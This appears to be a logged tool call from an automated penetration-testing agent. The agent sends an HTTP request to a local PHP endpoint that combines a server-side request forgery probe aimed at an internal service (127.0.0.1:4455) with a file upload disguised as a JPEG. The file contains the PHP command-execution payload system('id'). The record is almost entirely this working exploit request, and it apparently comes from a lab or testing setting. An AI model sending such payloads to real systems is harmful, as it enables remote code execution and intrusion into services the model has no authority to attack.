# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if changing the multipart field name from 'file' to 'image' triggers the internal API to process the uploaded file","directly_call_identifier":"internal_api_sku_process_image_field","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"url\"\r\n\r\nhttp://127.0.0.1:4455/sku_process\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"image\"; filename=\"test.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n\u003c?php system('id'); ?\u003e\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","content-type":"multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

